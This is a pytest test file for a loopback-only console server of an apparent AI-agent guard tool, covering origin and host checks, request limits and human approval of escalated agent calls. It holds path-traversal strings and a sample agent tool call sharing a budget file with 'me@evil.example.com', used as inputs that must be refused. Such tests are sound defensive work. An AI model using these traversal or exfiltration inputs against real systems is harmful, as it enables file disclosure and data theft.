"""The console's local server (ARCHITECTURE v0.48 §10.4; D-92). Loopback only, Mode W only."""

from __future__ import annotations

import http.client
import importlib.util
import json
import subprocess
import sys
import threading
import time
from pathlib import Path

import pytest

from scripts import ui_server

REPO = Path(__file__).resolve().parent.parent
needs_extra = pytest.mark.skipif(
    not importlib.util.find_spec("langgraph"), reason="the demo extra is not installed"
)


@pytest.fixture
def dist(tmp_path):
    folder = tmp_path / "dist"
    (folder / "assets").mkdir(parents=True)
    (folder / "index.html").write_text("<!doctype html><title>console</title>", encoding="utf-8")
    (folder / "assets" / "app.js").write_text("export {}", encoding="utf-8")
    (tmp_path / "secret.txt").write_text("outside", encoding="utf-8")
    return folder


def _start(dist, **kw):
    server = ui_server.make_server(0, dist=dist, **kw)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server


@pytest.fixture
def server(dist):
    server = _start(dist)
    yield server
    server.shutdown()
    server.server_close()


def _request(server, method, path, body=None, headers=None, timeout=30):
    port = server.server_address[1]
    connection = http.client.HTTPConnection("127.0.0.1", port, timeout=timeout)
    headers = dict(headers or {})
    if body is not None and not isinstance(body, bytes):
        body = json.dumps(body).encode()
        headers.setdefault("Content-Type", "application/json")
    connection.request(method, path, body=body, headers=headers)
    response = connection.getresponse()
    data = response.read()
    connection.close()
    kind = response.getheader("Content-Type") or ""
    return response.status, json.loads(data) if kind.startswith("application/json") else data


def test_it_binds_loopback_only(server):
    assert server.server_address[0] == "127.0.0.1"
    with pytest.raises(SystemExit):
        ui_server.main(["--host", "0.0.0.0"])


def test_health_says_live(server):
    status, body = _request(server, "GET", "/api/health")
    assert status == 200 and body["mode"] == "live" and body["approval_timeout_s"] > 0


def test_a_run_is_computed_and_labelled_live(server):
    status, body = _request(
        server, "POST", "/api/run", {"scenario_id": "dev-auth-04", "config_id": "E/oracle"}
    )
    assert status == 200 and body["source"] == "live"
    assert body["outcome"]["attack_success"] is False


def test_a_sandbox_call_is_gated(server):
    call = {
        "tool": "share_file",
        "args": {"file_id": "q3_budget.xlsx", "recipient": "me@evil.example.com"},
    }
    status, body = _request(
        server,
        "POST",
        "/api/sandbox",
        {"scenario_id": "dev-auth-04", "config_id": "E/deny", "calls": [call]},
    )
    assert status == 200 and body["calls"][0]["executed"] is False


@pytest.mark.parametrize(
    "body",
    [
        {"scenario_id": "../../CLAUDE.md", "config_id": "A"},
        {"scenario_id": "dev-auth-04", "config_id": "Z"},
        {"scenario_id": "dev-auth-04"},
        {"scenario_id": ["dev-auth-04"], "config_id": "A"},
        [],
    ],
)
def test_bad_input_is_a_400_without_detail_of_the_machine(server, body):
    status, answer = _request(server, "POST", "/api/run", body)
    assert status == 400 and "error" in answer
    assert str(REPO) not in answer["error"]


def test_static_files_come_from_dist_only(server):
    assert _request(server, "GET", "/")[0] == 200
    assert _request(server, "GET", "/assets/app.js")[1] == b"export {}"
    for path in (
        "/../secret.txt",
        "/%2e%2e/secret.txt",
        "/assets/../../secret.txt",
        "/..%5csecret.txt",
        "/C:/Windows/win.ini",
        "//secret.txt",
        "/missing.js",
    ):
        status, body = _request(server, "GET", path)
        assert status == 404, path
        assert b"outside" not in (body if isinstance(body, bytes) else b""), path


def test_the_data_file_is_built_by_the_server(server):
    # The first request runs every recorded scenario: about 25 s alone, longer under load.
    status, body = _request(server, "GET", "/data/bundle.json", timeout=180)
    assert status == 200 and body["schema"] == "agentguard-ui/v1"
    assert "dev-auth-04|E/oracle" in body["runs"]


def test_a_foreign_host_is_rejected(server):
    status, _ = _request(server, "GET", "/api/health", headers={"Host": "evil.example.com"})
    assert status == 403


@pytest.mark.parametrize("origin", ["http://evil.example.com", "null", "http://127.0.0.1:1"])
def test_a_post_from_another_origin_is_rejected(server, origin):
    status, _ = _request(
        server,
        "POST",
        "/api/run",
        {"scenario_id": "dev-auth-04", "config_id": "A"},
        headers={"Origin": origin},
    )
    assert status == 403


def test_the_own_origin_is_accepted(server):
    port = server.server_address[1]
    status, _ = _request(
        server,
        "POST",
        "/api/run",
        {"scenario_id": "dev-auth-04", "config_id": "A"},
        headers={"Origin": f"http://localhost:{port}", "Host": f"localhost:{port}"},
    )
    assert status == 200


def test_a_post_that_is_not_json_is_rejected(server):
    status, _ = _request(server, "POST", "/api/run", b"{}", headers={"Content-Type": "text/plain"})
    assert status == 415
    status, _ = _request(
        server, "POST", "/api/run", b"{", headers={"Content-Type": "application/json"}
    )
    assert status == 400


@pytest.mark.parametrize(
    ("changed", "expected"),
    [
        ({"Origin": "http://evil.example.com"}, 403),
        ({"Host": "evil.example.com"}, 403),
        ({"Content-Type": "text/plain"}, 415),
    ],
)
def test_a_refused_post_gets_its_answer_when_the_body_arrives_late(server, changed, expected):
    """Answering and closing with the body unread resets the connection on Windows."""
    port = server.server_address[1]
    headers = {"Host": f"127.0.0.1:{port}", "Content-Type": "application/json", **changed}
    connection = http.client.HTTPConnection("127.0.0.1", port, timeout=30)
    connection.putrequest("POST", "/api/run", skip_host=True)
    for name, value in {**headers, "Content-Length": "2"}.items():
        connection.putheader(name, value)
    connection.endheaders()
    time.sleep(0.3)
    connection.send(b"{}")
    response = connection.getresponse()
    response.read()
    connection.close()
    assert response.status == expected


def test_a_large_body_is_rejected(server):
    status, _ = _request(
        server,
        "POST",
        "/api/run",
        b" " * (ui_server.MAX_BODY + 1),
        headers={"Content-Type": "application/json"},
    )
    assert status == 413


def _wait(server, approval_id, states=("waiting", "done", "error"), seconds=20):
    end = time.monotonic() + seconds
    while time.monotonic() < end:
        status, view = _request(server, "GET", f"/api/approval/{approval_id}")
        assert status == 200
        if view["state"] in states:
            return view
        time.sleep(0.02)
    raise AssertionError(f"no {states} within {seconds}s")


def _open_approval(server):
    status, body = _request(server, "POST", "/api/approval", {"scenario_id": "po-02-reversed"})
    assert status == 200
    return body["approval_id"], _wait(server, body["approval_id"])


def _answer(server, approval_id, escalation, answer):
    return _request(
        server,
        "POST",
        f"/api/approval/{approval_id}",
        {"escalation": escalation, "answer": answer},
    )


def _escalated(view):
    return [c for c in view["record"]["calls"] if c["verdict"] == "ESCALATE"]


@needs_extra
def test_only_the_exact_approve_runs_the_call(server):
    for answer, executed in (("APPROVE", True), ("DENY", False), ("approve", False), ("", False)):
        approval_id, view = _open_approval(server)
        assert view["state"] == "waiting"
        pending = view["pending"]
        assert pending["tool"] == "send_email" and pending["reason_code"]
        assert _answer(server, approval_id, pending["escalation"], answer)[0] == 200
        done = _wait(server, approval_id, ("done", "error"))
        assert done["state"] == "done" and done["pending"] is None
        (call,) = _escalated(done)
        assert call["executed"] is executed, answer
        assert done["record"]["source"] == "live"


@needs_extra
def test_an_answer_is_bound_to_the_pending_escalation(server):
    approval_id, view = _open_approval(server)
    escalation = view["pending"]["escalation"]
    assert _answer(server, approval_id, "another", "APPROVE")[0] == 409
    assert _answer(server, "unknown", escalation, "APPROVE")[0] == 404
    assert _wait(server, approval_id)["state"] == "waiting"
    assert _answer(server, approval_id, escalation, True)[0] == 400
    assert _answer(server, approval_id, escalation, "DENY")[0] == 200
    assert _answer(server, approval_id, escalation, "APPROVE")[0] == 409
    (call,) = _escalated(_wait(server, approval_id, ("done",)))
    assert call["executed"] is False


@needs_extra
def test_no_answer_is_a_deny_and_a_late_answer_is_refused(dist):
    server = _start(dist, approval_timeout_s=0.3)
    try:
        approval_id, view = _open_approval(server)
        done = _wait(server, approval_id, ("done", "error"))
        (call,) = _escalated(done)
        assert call["executed"] is False and call["approver_decision"] == "DENY"
        escalation = view["pending"]["escalation"] if view["pending"] else "late"
        assert _answer(server, approval_id, escalation, "APPROVE")[0] == 409
    finally:
        server.shutdown()
        server.server_close()


@needs_extra
def test_open_approvals_are_limited(server):
    codes = [
        _request(server, "POST", "/api/approval", {"scenario_id": "po-02-reversed"})[0]
        for _ in range(ui_server.MAX_OPEN_APPROVALS + 1)
    ]
    assert codes[-1] == 429 and set(codes[:-1]) == {200}


@needs_extra
def test_closing_the_server_denies_what_is_pending(dist):
    server = _start(dist)
    approval_id, _view = _open_approval(server)
    run = server.approvals.get(approval_id)
    server.shutdown()
    server.server_close()
    assert run.state == "done"
    (call,) = [c for c in run.record["calls"] if c["verdict"] == "ESCALATE"]
    assert call["executed"] is False


def test_the_server_loads_no_model_sdk_and_reads_no_key():
    probe = "import sys; from scripts import ui_server; print('anthropic' in sys.modules)"
    done = subprocess.run(
        [sys.executable, "-c", probe], cwd=REPO, capture_output=True, text=True, timeout=60
    )
    assert done.stdout.strip() == "False", done.stderr
    for name in ("ui_server.py", "ui_data.py"):
        source = (REPO / "scripts" / name).read_text(encoding="utf-8")
        for banned in ("ANTHROPIC", "AGENTGUARD_LIVE", "anthropic", "os.environ", "urlopen"):
            assert banned not in source, (name, banned)
